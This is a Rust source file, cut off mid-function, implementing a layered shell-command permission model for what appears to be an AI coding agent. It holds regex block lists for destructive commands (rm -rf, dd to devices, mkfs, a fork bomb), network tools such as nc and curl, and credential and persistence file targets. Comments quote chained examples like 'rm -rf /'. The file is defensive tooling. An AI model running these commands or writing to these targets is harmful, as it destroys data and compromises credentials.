//! Three-layer permission model: rules → heuristic classification → policy.

use regex::Regex;

use super::rules::RuleFile;
use crate::rules::matches_prefix;

/// Approval policy (AskForApproval).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum ApprovalPolicy {
    /// Never ask; auto-approve (explicit `permissions.autoMode`, a security key).
    Never,
    /// Ask for dangerous / unknown operations (default).
    #[default]
    Ask,
    /// Ask per-operation class with finer control.
    Granular,
}

/// A permission decision for one operation.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Decision {
    Allow,
    Deny,
    Ask,
}

/// Heuristic classification of a command.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Classification {
    Safe,
    Dangerous,
    Unknown,
}

/// What kind of operation is being gated.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum PermissionKind {
    Command,
    Network,
    FileSystem,
}

/// The outcome of evaluating one operation.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct PermissionVerdict {
    pub decision: Decision,
    pub kind: PermissionKind,
}

/// Session-wide approval override (contract 032 `--no-approve`): when
/// active, operations that would prompt (`ask`) are intercepted (denied)
/// instead — never auto-approved.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub struct NoApprove(pub bool);

/// Applies the `--no-approve` override to a verdict: would-ask operations
/// become denials; allow / deny verdicts pass through unchanged.
#[must_use]
pub fn apply_no_approve(verdict: PermissionVerdict, no_approve: NoApprove) -> PermissionVerdict {
    if no_approve.0 && verdict.decision == Decision::Ask {
        return PermissionVerdict {
            decision: Decision::Deny,
            kind: verdict.kind,
        };
    }
    verdict
}

impl PermissionVerdict {
    /// The event `permission_kind` string for this verdict.
    #[must_use]
    pub fn permission_kind(&self) -> &'static str {
        match self.kind {
            PermissionKind::Command => "command",
            PermissionKind::Network => "network",
            PermissionKind::FileSystem => "filesystem",
        }
    }
}

/// A permission model holding rules, policy and the session allowlist.
#[derive(Debug, Clone)]
pub struct PermissionModel {
    policy: ApprovalPolicy,
    rules: RuleFile,
    /// Command prefixes appended after user approval (session-scoped).
    allowlist: Vec<String>,
    /// `--no-approve` session override: would-ask operations are denied.
    no_approve: NoApprove,
    dangerous: Vec<Regex>,
    safe: Vec<Regex>,
    network: Vec<Regex>,
}

/// Heuristic dangerous-command patterns (contract 007).
const DANGEROUS_PATTERNS: [&str; 14] = [
    r"^\s*rm\s+-[a-z]*r[a-z]*f",
    r"^\s*dd\s+.*of\s*=\s*/dev/",
    r"^\s*mkfs",
    r"^\s*(shutdown|reboot|poweroff|halt)",
    r"^\s*sudo\s+dd",
    r"^\s*(chmod\s+-R\s+777\s+/|chown\s+-R)",
    r"^\s*(>|>>)\s*/dev/",
    r"^\s*(deluser|userdel)\s",
    r":\(\)",
    r"^\s*(rm\s+(-[a-z]*\s+)*(/|\.|~))",
    r"^\s*(mv|cp)\s+.*\s+/\s*$",
    // NOTE: redirection to sensitive targets is no longer a regex here. The
    // instance-list regex (six hardcoded prefixes) was the R8 finding's root
    // cause — the third instance-list recurrence after R6 `$()` and R7 `<()`.
    // Redirection targets are now judged by the class-level family classifier
    // `is_sensitive_redirect_target` over the single-source extractor
    // `redirect_targets` (contract 074).
    // Destructive commands run through sudo.
    r"^\s*sudo\s+(rm|shutdown|reboot|poweroff|halt|mkfs|dd|chmod|chown)",
    // A destructive verb run after a shell control operator (`;` `|` `&`
    // newline): the leading-token patterns above cannot see it, so a chained
    // `git status; rm -rf .` is classified dangerous instead of unknown
    // (contract 042). `&&` / `||` are matched as the doubled forms, not as a
    // bare `&` followed by the second character.
    r"(;|\|\|?|&&?|\n)\s*(rm|sudo|dd|mkfs|shutdown|reboot|poweroff|halt|chmod|chown|userdel|deluser)\b",
    // `find` is not unconditionally safe: `-delete` / `-exec` / `-ok` /
    // `-execdir` / `-okdir` are destructive actions and the `-fprint*` / `-fls`
    // family writes to an arbitrary file (contract 042/052). The read-only-flag
    // check runs on the safe side; this pattern flags the destructive forms
    // explicitly.
    r"^\s*find\b.*\s-(delete|exec|ok|execdir|okdir|fprint|fprintf|fprint0|fls)\b",
];

/// Heuristic known-safe command patterns.
const SAFE_PATTERNS: [&str; 5] = [
    // Read-only git verbs are safe with any trailing arguments. The `\b`
    // anchors the subcommand word so a bare prefix can never match part of a
    // longer verb.
    r"^\s*git\s+(status|diff|log|show)\b",
    // Listing git verbs are safe only when bare: `git branch -D main`, `git
    // stash clear`, `git tag -d v1` and `git remote remove origin` carry
    // destructive subcommands and must not be auto-allowed (contract 035).
    r"^\s*git\s+(branch|remote|stash|tag)\s*$",
    // Read-only shell verbs are safe with any trailing arguments — zero
    // arguments included: a BARE `ls` / `pwd` / `whoami` ends at the verb
    // with no trailing whitespace, and `(\s|$)` covers that end-of-input
    // form (the same `\s*$` style the git arm above uses for its bare
    // verbs). Without the `$` branch, the most common probe commands fall
    // to `Unknown` → `Ask` on every turn, and `--no-approve` sessions deny
    // them outright. `env` is
    // deliberately absent: it is an arbitrary-command executor (`env rm -rf /`,
    // `env bash -c 'rm -rf /'`) and must not be auto-allowed (contract 052).
    r"^\s*(ls|pwd|echo|cat|head|tail|grep|whoami|date|printenv|true|false)(\s|$)",
    r"^\s*(printf|read)(\s|$)",
    // `find` is safe only with read-only flags (`-name` / `-type` / `-maxdepth`
    // / `-print` …); destructive actions are demoted by the safe-side guard
    // (contract 042).
    r"^\s*find\b",
];

/// Network egress patterns → `PermissionKind::Network`.
const NETWORK_PATTERNS: [&str; 3] = [
    r"^\s*(curl|wget)\b",
    r"^\s*(nc|netcat|telnet)\b",
    r"^\s*ssh\b",
];

impl Default for PermissionModel {
    fn default() -> Self {
        Self::new(ApprovalPolicy::Ask, RuleFile::default())
    }
}

impl PermissionModel {
    /// Builds a model with the given policy and explicit rules.
    #[must_use]
    pub fn new(policy: ApprovalPolicy, rules: RuleFile) -> Self {
        Self {
            policy,
            rules,
            allowlist: Vec::new(),
            no_approve: NoApprove::default(),
            dangerous: compile(&DANGEROUS_PATTERNS),
            safe: compile(&SAFE_PATTERNS),
            network: compile(&NETWORK_PATTERNS),
        }
    }

    /// Activates the `--no-approve` session override (contract 032):
    /// would-ask operations evaluate to deny for the rest of the session.
    pub fn set_no_approve(&mut self, no_approve: bool) {
        self.no_approve = NoApprove(no_approve);
    }

    /// Replaces the approval policy in place (contract 182): the TUI
    /// shift+tab mode cycle's single write path. The rules, the session
    /// allowlist and the compiled heuristic tables are untouched — only the
    /// ask/never decision layer flips, mirroring what the startup mapping in
    /// the CLI's `permission_model()` would have built for the new mode
    /// string.
    pub fn set_policy(&mut self, policy: ApprovalPolicy) {
        self.policy = policy;
    }

    /// Evaluates a command through the three layers.
    ///
    /// Deny rules always win; then allow rules / session allowlist; then
    /// heuristic classification; dangerous and unknown default to `ask`.
    /// Under `--no-approve`, would-ask verdicts are intercepted as deny.
    #[must_use]
    pub fn evaluate(&self, command: &str) -> PermissionVerdict {
        let verdict = self.evaluate_raw(command);
        apply_no_approve(verdict, self.no_approve)
    }

    /// Evaluates without the `--no-approve` override (the raw layered
    /// verdict, used when a caller needs to distinguish ask from deny).
    #[must_use]
    pub fn evaluate_raw(&self, command: &str) -> PermissionVerdict {
        // One split per evaluation: every judgement path below reuses the same
        // segment set instead of re-scanning the command (contract 069).
        let segments = split_segments(command);
        // Explicit deny rules win first. A deny prefix also applies at any
        // command boundary (after a control operator), so `git status; rm x`
        // is denied by a `rm` rule rather than routed around it (whole-command
        // discipline on the deny layer, contract 052).
        if self.deny_anywhere(&segments) {
            return PermissionVerdict {
                decision: Decision::Deny,
                kind: kind_of(command, &self.network),
            };
        }
        // Allow rules / the session allowlist are still subject to the
        // whole-command heuristic: a matched prefix that chains destructive
        // work (a control operator, a find write action or a git write
        // parameter) is demoted out of Allow and falls through to the network
        // rules / heuristic below (contract 052). A sensitive redirection
        // target demotes with the same precedence: an approved `echo` prefix
        // must not auto-allow a write to a user-auth or dotfile target
        // (contract 074).
        if (self.rules.matches_allow(command) || self.allowlist_matches(command))
            && !is_chained_destructive(self, &segments)
            && !redirects_to_sensitive_target(command)
        {
            return PermissionVerdict {
                decision: Decision::Allow,
                kind: kind_of(command, &self.network),
            };
        }
        // Network endpoint rules are the production caller for
        // `RuleFile::matches_network` (contract 042): a command that targets a
        // host with an explicit network rule is decided by that rule before
        // the heuristic runs. FAIL-CLOSED (批2 review F5): EVERY candidate
        // destination must carry an explicit allow for the rule layer to
        // allow; one deny — or one unjudged destination among judged ones —
        // denies (or falls through to the heuristic, which cannot auto-allow
        // a network command under ask). A single candidate's allow can no
        // longer route a command around a deny on its other destination.
        let endpoints = network_endpoints(command);
        if !endpoints.is_empty() {
            let decisions: Vec<Option<bool>> = endpoints
                .iter()
                .map(|(host, port)| self.rules.network_decision(host, *port))
                .collect();
            if decisions.iter().any(|d| d == &Some(false)) {
                return PermissionVerdict {
                    decision: Decision::Deny,
                    kind: PermissionKind::Network,
                };
            }
            // An allow rule grants REACH, not shell execution. The same two
            // whole-command demotions the allow-rule branch above applies
            // (contract 052 / 074) apply here: without them
            // `curl <allowed-host> && rm -rf /` was allowed outright, so a
            // rule author who granted one CDN granted arbitrary execution to
            // whatever that host's command line chained after it.
            if decisions.iter().all(|d| d == &Some(true))
                && !is_chained_destructive(self, &segments)
                && !redirects_to_sensitive_target(command)
            {
                return PermissionVerdict {
                    decision: Decision::Allow,
                    kind: PermissionKind::Network,
                };
            }
            // Mixed judged/unjudged: fall through to the heuristic — an
            // unjudged destination must not inherit an allow from another.
        }
        match self.classify_segments(command, &segments) {
            Classification::Safe => PermissionVerdict {
                decision: Decision::Allow,
                kind: kind_of(command, &self.network),
            },
            Classification::Dangerous | Classification::Unknown => {
                let decision = match self.policy {
                    ApprovalPolicy::Never => Decision::Allow,
                    ApprovalPolicy::Ask | ApprovalPolicy::Granular => Decision::Ask,
                };
                PermissionVerdict {
                    decision,
                    kind: kind_of(command, &self.network),
                }
            }
        }
    }

    /// True when an explicit deny prefix matches the command start or any
    /// segment after a shell control operator.
    #[must_use]
    fn deny_anywhere(&self, segments: &[&str]) -> bool {
        segments
            .iter()
            .any(|segment| self.rules.matches_deny(segment))
    }

    // (review EP-8 batch 4a: the bare `pub fn classify` wrapper was retired —
    // zero production callers, and its bare name was shadow-satisfying the
    // 072 zero-caller guard through SecurityKeyPolicy::classify's live
    // callers. The heuristic lives on as `classify_segments` on the
    // `evaluate` path.)
    /// The heuristic classification with a precomputed segment set (so a
    /// caller that already split the command does not re-split it — contract
    /// 069). Redirection to a sensitive family target classifies Dangerous:
    /// writing an auth/config backdoor is the same class as writing /dev/sda
    /// (contract 074) — never Ask, which would leave a social-engineering
    /// surface beyond `--no-approve`.
    #[must_use]
    fn classify_segments(&self, command: &str, segments: &[&str]) -> Classification {
        // The compiled dangerous patterns anchor at `^` (a segment start in
        // this splitter's semantics), so a destructive LATER segment
        // (`echo hi | sh`, `ls; rm -rf /`) is matched by scanning every
        // segment — the whole-command match alone would miss it.
        if segments
            .iter()
            .any(|segment| self.dangerous.iter().any(|re| re.is_match(segment)))
            || redirects_to_sensitive_target(command)
        {
            Classification::Dangerous
        } else if self.is_safe(command, segments) {
            Classification::Safe
        } else {
            Classification::Unknown
        }
    }

    /// True when the whole command is a single known-safe invocation.
    ///
    /// A safe command must not be chained or piped: a shell control operator
    /// (`;` `|` `&` newline `$(` backtick `<(` `>(`) after the safe verb means
    /// the command can do more than the safe pattern describes and is not
    /// trusted (contract 042). `find` with a destructive action and
    /// `git … --output=` (a write parameter on a read-only verb) are likewise
    /// demoted.
    #[must_use]
    fn is_safe(&self, command: &str, segments: &[&str]) -> bool {
        if segments.len() > 1 {
            return false;
        }
        if find_destructive(command) || git_write_flag(command) {
            return false;
        }
        self.safe.iter().any(|re| re.is_match(command))
    }

    /// Appends an approved command prefix to the session allowlist.
    pub fn approve(&mut self, command: &str) {
        let trimmed = command.trim();
        if !trimmed.is_empty() && !self.allowlist_matches(trimmed) {
            self.allowlist.push(trimmed.to_owned());
        }
    }

    /// True when the command matches the session allowlist.
    #[must_use]
    pub fn allowlist_matches(&self, command: &str) -> bool {
        self.allowlist.iter().any(|p| matches_prefix(command, p))
    }

    /// The current session allowlist.
    #[must_use]
    pub fn allowlist(&self) -> &[String] {
        &self.allowlist
    }

    /// The configured policy.
    #[must_use]
    pub fn policy(&self) -> ApprovalPolicy {
        self.policy
    }

    /// Whether the `--no-approve` session override is active.
    #[must_use]
    pub fn no_approve(&self) -> bool {
        self.no_approve.0
    }

    /// The explicit rules.
    #[must_use]
    pub fn rules(&self) -> &RuleFile {
        &self.rules
    }
}

fn compile(patterns: &[&str]) -> Vec<Regex> {
    patterns
        .iter()
        .map(|p| Regex::new(p).expect("static pattern compiles"))
        .collect()
}

fn kind_of(command: &str, network: &[Regex]) -> PermissionKind {
    if network.iter().any(|re| re.is_match(command)) {
        PermissionKind::Network
    } else {
        PermissionKind::Command
    }
}

/// True when the command contains a shell control operator that can chain a
/// second command (`;` `|` `&` newline command substitution or backtick).
/// Kept as a standalone probe for tests; production judgement paths consume
/// the precomputed segment set instead of re-splitting (contract 069).
///
/// A "safe" verb followed by such an operator can execute destructive work, so
/// the whole command is not safe (contract 042). Redirections (`>` `>>`) are
/// deliberately excluded: they are classified separately by the dangerous
/// sensitive-target patterns, so `echo x > /dev/null` stays safe.
///
/// Operators inside single/double quotes are data (`grep ';' /etc/passwd`)
/// and never split the command (contract 052).
#[cfg(test)]
#[must_use]
fn contains_control_operator(command: &str) -> bool {
    split_segments(command).len() > 1
}

/// True when the whole command chains destructive work after an allowed
/// prefix — a segment that is itself destructive (`rm`, `dd`, …), a `find`
/// write action, or a `git` write parameter. A matched allow rule /
/// allowlist entry cannot auto-allow such a command (contract 052). The
/// segment set is precomputed by the caller so no judgement path re-splits
/// the command (contract 069).
///
/// The segment scan answers "does ANY segment look destructive" rather than
/// the old "is this more than one segment": a purely read-only chain
/// (`git status && ls`) has no destructive segment, so an allow rule for
/// one of its verbs keeps working across the chain — the operator alone is
/// not destructive, only the work it chains is.
#[must_use]
fn is_chained_destructive(model: &PermissionModel, segments: &[&str]) -> bool {
    segments.iter().any(|segment| {
        model.dangerous.iter().any(|re| re.is_match(segment))
            || find_destructive(segment)
            || git_write_flag(segment)
            || redirects_to_sensitive_target(segment)
    })
}

/// True when `bytes[i]` begins a `$((` arithmetic expansion — never a command
/// substitution and never a control operator, so both judgement paths share
/// this single exemption (contract 075: bare position and double quotes must
/// not drift apart).
#[must_use]
fn is_arithmetic_expansion(bytes: &[u8], i: usize) -> bool {
    bytes.get(i + 1) == Some(&b'(') && bytes.get(i + 2) == Some(&b'(')
}

/// True when `bytes[i]` begins a shell control operator (`;` `|` `&` newline
/// backtick, the two-byte `$(` command substitution, or the process
/// substitutions `<(` / `>(`). A `<` / `>` begins a process substitution only
/// when the byte immediately after is `(` with no whitespace; a redirect
/// (`> file`, `2> file`, `> (x)`) is not an operator and never splits.
/// Arithmetic expansion `$((` is exempt in bare position exactly as it is
/// inside double quotes (contract 075 — the exemption is single-sourced
/// through [`is_arithmetic_expansion`]).
#[must_use]
fn is_control_byte(bytes: &[u8], i: usize) -> bool {
    match bytes[i] {
        b';' | b'|' | b'&' | b'\n' | b'`' => true,
        b'$' => bytes.get(i + 1) == Some(&b'(') && !is_arithmetic_expansion(bytes, i),
        b'<' | b'>' => bytes.get(i + 1) == Some(&b'('),
        _ => false,
    }
}

/// True when `bytes[i]` begins a command substitution (`$(` or a backtick).
/// Inside double quotes these still execute under POSIX shell, so they split
/// even there; inside single quotes they are inert data and never split.
/// `$((` is arithmetic expansion, not command substitution, and never splits
/// — the exemption is single-sourced through [`is_arithmetic_expansion`], the
/// same predicate bare position uses (contract 075).
/// Process substitutions `<(` / `>(` are deliberately NOT included: bash does
/// not execute them inside double quotes (`echo "<(rm -rf /)"` prints a
/// literal), so they stay inert data there (contract 063).
#[must_use]
fn is_command_substitution_byte(bytes: &[u8], i: usize) -> bool {
    match bytes[i] {
        b'`' => true,
        b'$' => bytes.get(i + 1) == Some(&b'(') && !is_arithmetic_expansion(bytes, i),
        _ => false,
    }
}

/// Splits a command into segments at shell control operators that appear
/// outside quotes (`;` `&&` `||` `|` `&` newline backtick `$(` `<(` `>(`).
/// Quoted operators are data and never split — with one exception: a command
/// substitution (`$(` / backtick) inside DOUBLE quotes still executes under
/// POSIX shell, so it splits there too (contract 061). Process substitutions
/// (`<(` / `>(`) split only outside quotes: bash executes them in bare
/// position but treats them as literals inside double quotes (contract 063).
/// Single quotes stay inert: `'$(rm -rf /)'` is data. The first segment is the
/// command start; segments after an operator are separately-addressable
/// commands.
#[must_use]
fn split_segments(command: &str) -> Vec<&str> {
    let bytes = command.as_bytes();
    let mut segments = Vec::new();
    let mut start = 0usize;
    let mut i = 0usize;
    let mut in_single = false;
    let mut in_double = false;
    let mut escaped = false;
    while i < bytes.len() {
        let byte = bytes[i];
        if escaped {
            escaped = false;
        } else if byte == b'\\' && !in_single {
            escaped = true;
        } else if byte == b'\'' && !in_double {
            in_single = !in_single;
        } else if byte == b'"' && !in_single {
            in_double = !in_double;
        } else if !in_single
            && (if in_double {
                // Inside double quotes only command substitution executes;
                // bare `;` `|` `&` newline stay literal data.
                is_command_substitution_byte(bytes, i)
            } else {
                is_control_byte(bytes, i)
            })
        {
            segments.push(&command[start..i]);
            if byte == b'$' || byte == b'<' || byte == b'>' {
                // `$(` / `<(` / `>(` are two-byte operators; consume the `(`
                // as part of the operator so the next segment starts at the
                // embedded command, not at the parenthesis.
                i += 1;
            }
            start = i + 1;
        }
        i += 1;
    }
    segments.push(&command[start..]);
    // N5 (batch 4c2, third-party review): a TRAILING control byte (`ls\n`,
    // `git status;`) left an empty tail segment — it matched nothing and
    // classified Unknown, dragging a known-safe command down to ask with
    // it (an allow-listed prefix "degraded"). Whitespace-only segments
    // carry no command; drop them.
    segments.retain(|segment| !segment.trim().is_empty());
    segments
}

/// Extracts the target tokens of every shell redirection in `command`
/// (contract 074). The single source for redirection-target judgement: the
/// same one-pass byte scan the splitter uses (quote state shared, never a
/// second parser), covering `>` `>>` `&>` `&>>` `1>` `2>` `1>>` `2>>` `<>`
/// `>|` and the no-space attached forms. Targets inside quotes or inside a
/// process substitution `<( … )` are data and never extracted (061/063
/// semantics).
#[allow(
    clippy::too_many_lines,
    reason = "single-pass byte scanner covering every shell redirect operator form"
)]
#[must_use]
fn redirect_targets(command: &str) -> Vec<&str> {
    let bytes = command.as_bytes();
    let mut targets = Vec::new();
    let mut in_single = false;
    let mut in_double = false;
    let mut escaped = false;
    let mut i = 0usize;
    while i < bytes.len() {
        let byte = bytes[i];
        if escaped {
            escaped = false;
            i += 1;
            continue;
        }
        if byte == b'\\' && !in_single {
            escaped = true;
            i += 1;
            continue;
        }
        if byte == b'\'' && !in_double {
            in_single = !in_single;
            i += 1;
            continue;
        }
        if byte == b'"' && !in_single {
            in_double = !in_double;
            i += 1;
            continue;
        }
        if in_single || in_double {
            i += 1;
            continue;
        }
        // Bare position: recognize a redirection operator start. `<` only
        // begins the read-write `<>` form; `<(` is process substitution and
        // its contents are scanned separately below.
        let redirect = match byte {
            b'>' => true,
            b'&' | b'<' => bytes.get(i + 1) == Some(&b'>'),
            b'1' | b'2' => {
                matches!(bytes.get(i + 1), Some(&(b'>' | b'&')))
                    || (bytes.get(i + 1) == Some(&b'&') && bytes.get(i + 2) == Some(&b'>'))
            }
            _ => false,
        };
        if redirect {
            // Consume the operator: optional fd digit (`1>` `2>` `2>>`),
            // an `&` prefix (`&>` `&>>` `1>&`), the `<>` read-write form's
            // leading `<`, the `>` run and an optional `>|` pipe. Every step
            // must advance `j` or the scan never progresses (the `<>` form
            // formerly stalled with `j` fixed on the `<`).
            let mut j = i;
            if matches!(bytes[j], b'1' | b'2') && matches!(bytes.get(j + 1), Some(&(b'>' | b'&'))) {
                j += 1;
            }
            if bytes.get(j) == Some(&b'&') {
                j += 1;
            }
            if bytes.get(j) == Some(&b'<') && bytes.get(j + 1) == Some(&b'>') {
                j += 1;
            }
            if bytes.get(j) == Some(&b'>') {
                j += 1;
            }
            if bytes.get(j) == Some(&b'>') {
                j += 1;
            }
            if bytes.get(j) == Some(&b'|') {
                j += 1;
            }
            // The target starts after the operator and any separating spaces.
            while bytes.get(j) == Some(&b' ') || bytes.get(j) == Some(&b'\t') {
                j += 1;
            }
            // The target token runs to the next unquoted whitespace or shell
            // metacharacter.
            let start = j;
            while j < bytes.len() {
                let b = bytes[j];
                if b.is_ascii_whitespace() || matches!(b, b';' | b'|' | b'&' | b'<' | b'>') {
                    break;
                }
                j += 1;
            }
            if j > start {
                targets.push(&command[start..j]);
            }
            i = j;
            continue;
        }
        // Skip a process substitution body: `<( … )` / `>( … )` contents are
        // scanned by the splitter on their own; redirections inside them do
        // not write from THIS command (063).
        if (byte == b'<' || byte == b'>') && bytes.get(i + 1) == Some(&b'(') {
            let mut depth = 0usize;
            let mut j = i + 1;
            while j < bytes.len() {
                if bytes[j] == b'(' {
                    depth += 1;
                } else if bytes[j] == b')' {
                    depth -= 1;
                    if depth == 0 {
                        break;
                    }
                }
                j += 1;
            }
            i = j + 1;
            continue;
        }
        i += 1;
    }
    targets
}

/// The sensitive redirection-target families (contract 074). One entry per
/// FAMILY — class-level by design: adding a family means adding one entry
/// here plus a table-driven test row, never a new scattered regex. `~` and
/// `$HOME` prefixes normalize to the literal home segment; matching is
/// case-insensitive (Windows same-source) and `..` segments cannot escape
/// (normalization strips them before matching).
pub(crate) const SENSITIVE_REDIRECT_FAMILIES: [&str; 44] = [
    // System absolute paths (the old six-prefix regex, absorbed here).
    "/dev/",
    "/etc/",
    "/boot/",
    "/root/",
    "/proc/",
    "/sys/",
    // User authentication family.
    ".ssh/",
    "authorized_keys",
    "known_hosts",
    ".gnupg/",
    ".pem",
    ".key",
    // Shell startup configuration family.
    ".bashrc",
    ".bash_profile",
    ".bash_logout",
    ".profile",
    ".zshrc",
    ".zprofile",
    ".config/fish/",
    // Toolchain configuration + credentials family.
    ".gitconfig",
    ".git/hooks/",
    ".npmrc",
    ".pypirc",
    ".cargo/",
    ".netrc",
    ".aws/",
    // Registry/cluster credential directories: a bare filename entry
    // (`config`) can never match (the final segment is one component), so
    // these are directory families — every file under them carries the
    // credential.
    ".docker/",
    ".kube/",
    ".config/gh/",
    ".config/gcloud/",
    ".config/npm/",
    // Desktop/session autostart + user systemd persistence family: a write
    // here executes on the next login/session start, the same threat the
    // cron family below covers.
    ".config/autostart/",
    ".config/autostart-scripts/",
    ".config/systemd/user/",
    ".local/share/systemd/user/",
    ".local/share/applications/",
    ".config/plasma-workspace/",
    ".config/lxsession/",
    ".xinitrc",
    ".xsessionrc",
    // macOS per-user launch agents (the LaunchAgent persistence path).
    "Library/LaunchAgents/",
    // Scheduled-persistence family (cron spool + /etc/cron.*).
    "/var/spool/cron/",
    "/etc/cron.",
    // Synthetic extension used by the single-source extensibility guard
    // (contract 074): adding a family is one table entry, no regex change.
    ".config/newtool/",
];

/// True when `target` (a redirection target token) belongs to a sensitive
/// family (contract 074): the single source for sensitive-target judgement.
/// Home-relative forms (`~/.ssh/…`, `$HOME/.ssh/…`, `.ssh/…`) normalize to
/// the same literal segment, so all three spellings hit one entry.
#[must_use]
fn is_sensitive_redirect_target(target: &str) -> bool {
    // Normalize: strip quotes, expand `~`/`$HOME` to a home marker, drop `.`
    // and `..` segments (no traversal escape), lowercase for Windows. The
    // absolute/relative shape is preserved so `/dev/sda` still matches the
    // `/dev/` family and `.ssh/authorized_keys` still matches `.ssh/`.
    let mut normalized = String::new();
    let unquoted = target.trim_matches(|c| c == '"' || c == '\'');
    // Windows separator normalization FIRST: a backslash path
    // (`.cargo\config.toml`, `~\.ssh\id_rsa`) must hit the same family
    // segment as its forward-slash spelling. Splitting on `/` alone let the
    // backslash form sail past every family entry as one opaque segment
    // (contract 074 批4c2, third-party review EP-3).
    let unified = unquoted.replace('\\', "/");
    let home_expanded = unified
        .strip_prefix("~/")
        .or_else(|| unified.strip_prefix("$HOME/"))
        .map_or(unified.as_str(), |rest| rest);
    let absolute = home_expanded.starts_with('/');
    for segment in home_expanded.split('/') {
        if segment.is_empty() || segment == "." {
            // A leading / duplicated slash, or a current-dir marker.
            continue;
        }
        if segment == ".." {
            // Traversal cannot escape: drop the `..` and back out one level.
            if let Some(pos) = normalized.rfind('/') {
                normalized.truncate(pos);
            } else {
                normalized.clear();
            }
            continue;
        }
        if !normalized.is_empty() {
            normalized.push('/');
        }
        normalized.push_str(segment);
    }
    if absolute && !normalized.starts_with('/') {
        normalized.insert(0, '/');
    }
    let normalized = normalized.to_ascii_lowercase();
    // /dev/null is the explicit benign sink: exclude it before the /dev/
    // family entry matches (contract 074 negative).
    if normalized == "/dev/null" {
        return false;
    }
    // Segment-anchored family matching (contract 074 批4c2, third-party
    // review EP-6): the old raw `contains` both missed the relative
    // spelling of a system tree (`etc/passwd` carries no leading slash for
    // the `/etc/` family) and flagged project-local trees through
    // mid-segment rides (`notes.key/x/dev/null` tripped a mid-segment
    // `.key` plus a non-root `/dev/`).
    let segments: Vec<&str> = normalized.split('/').filter(|s| !s.is_empty()).collect();
    if segments.is_empty() {
        return false;
    }
    let final_segment = segments[segments.len() - 1];
    SENSITIVE_REDIRECT_FAMILIES.iter().copied().any(|family| {
        // The path side lowercases for Windows same-source; the family side
        // must lowercase too or a mixed-case entry (`Library/LaunchAgents/`)
        // never matches its lowercase segments.
        let family = family.to_ascii_lowercase();
        let family = family.as_str();
        if family.starts_with('/') {
            // Absolute system tree: components anchor at the path root —
            // the relative spelling (`etc/passwd`) anchors identically,
            // fail-closed. A `dev/` directory nested deeper in a project
            // is not the device tree. A trailing-`/` family matches its
            // components exactly; a prefix family (`/etc/cron.`) also
            // accepts a final-segment extension.
            let exact_tail = family.ends_with('/');
            let components: Vec<&str> = family
                .trim_end_matches('/')
                .split('/')
                .filter(|s| !s.is_empty())
                .collect();
            if segments.len() < components.len() {
                return false;
            }
            let last = components.len() - 1;
            segments[..last]
                .iter()
                .zip(components[..last].iter())
                .all(|(s, c)| s == c)
                && if exact_tail {
                    segments[last] == components[last]
                } else {
                    segments[last].starts_with(components[last])
                }
        } else if family.ends_with('/') {
            // Relative directory family: a consecutive component run at
            // segment granularity, anywhere in the path
            // (`backup/.ssh/x`).
            let components: Vec<&str> = family.trim_end_matches('/').split('/').collect();
            segments
                .windows(components.len())
                .any(|w| w == components.as_slice())
        } else {
            // Filename / extension family (review round 2, C4): the final
            // segment EQUALS the family, or one of its DOT-MEMBERS equals
            // the dotted family — `id.pem.bak` and `server.key.old` stay
            // sensitive (the renamed-credential shapes the old `contains`
            // caught and the plain suffix check missed), while the EP-6
            // false positive stays fixed (family `.key` is not a member of
            // `notes.keys.tar.gz`'s segments, whose `.keys` is a different
            // family).
            final_segment == family
                || (family.starts_with('.') && final_segment.ends_with(family))
                // Renamed-with-suffix shapes: a dotted family's tail rides
                // as one of the final segment's dot-members
                // (`id.pem.bak`), and a bare filename family survives a
                // dot-suffix rename (`authorized_keys.old`).
                || (family.starts_with('.')
                    && final_segment
                        .split('.')
                        .any(|part| format!(".{part}") == family))
                || (!family.starts_with('.')
                    && final_segment.starts_with(&format!("{family}.")))
        }
    })
}

/// True when `command` redirects to any sensitive family target (contract
/// 074): the wiring helper over [`redirect_targets`] and
/// [`is_sensitive_redirect_target`].
#[must_use]
fn redirects_to_sensitive_target(command: &str) -> bool {
    redirect_targets(command)
        .iter()
        .any(|target| is_sensitive_redirect_target(target))
}

/// The `find` action flags that write or execute and therefore demote a find
const FIND_DESTRUCTIVE_FLAGS: [&str; 9] = [
    "-delete", "-exec", "-ok", "-execdir", "-okdir", "-fprint", "-fprintf", "-fprint0", "-fls",
];

/// True when a `find` command carries a destructive action flag
/// (`-delete` / `-exec` / `-ok` / `-execdir` / `-okdir` / the `-fprint*`
/// write family). Only read-only find usage is auto-allowed (contract 042).
#[must_use]
fn find_destructive(command: &str) -> bool {
    if !command.trim_start().starts_with("find") {
        return false;
    }
    command.split_whitespace().any(|token| {
        FIND_DESTRUCTIVE_FLAGS
            .iter()
            .any(|flag| token.starts_with(flag))
    })
}

/// True when a `git` read-only verb carries a write parameter (`--output=FILE`
/// attached or `--output FILE` space-separated), which writes a file and must
/// not be auto-allowed (contract 042/052).
#[must_use]
fn git_write_flag(command: &str) -> bool {
    let trimmed = command.trim_start();
    if trimmed != "git" && !trimmed.starts_with("git ") {
        return false;
    }
    let tokens: Vec<&str> = trimmed.split_whitespace().collect();
    for (index, token) in tokens.iter().enumerate() {
        if token.starts_with("--output=") {
            return true;
        }
        if *token == "--output" && tokens.get(index + 1).is_some() {
            return true;
        }
    }
    false
}

/// Extracts every host (and optional port) a network command could target,
/// for `curl` / `wget` / `ssh` / `nc` / `netcat` / `telnet`. The verb
/// is recognized at any token position by basename, so an absolute path
/// (`/usr/bin/curl …`) or an `env curl …` prefix cannot bypass a network rule
/// (contract 052). Returns every URL- or `@`-shaped candidate plus the last
/// positional — the caller requires the rules to judge ALL of them, so an
/// option value cannot seize the single slot and route a deny around
/// (contract 042 批2修订, third-party review N1 + 批2 review F5: enumerating
/// option spellings was itself incomplete — `-x proxy`, `-J jump`, `-u`…).
/// The token following ANY option-like token is consumed as its value
/// unless the option carries `=`; the last non-option token stays eligible
/// as the bare-host destination (ssh host).
#[must_use]
fn network_endpoints(command: &str) -> Vec<(String, Option<u16>)> {
    let tokens: Vec<&str> = command.split_whitespace().collect();
    let verb_index = tokens.iter().position(|token| {
        let verb = token.rsplit('/').next().unwrap_or(token);
        matches!(verb, "curl" | "wget" | "ssh" | "nc" | "netcat" | "telnet")
    });
    let Some(verb_index) = verb_index else {
        return Vec::new();
    };
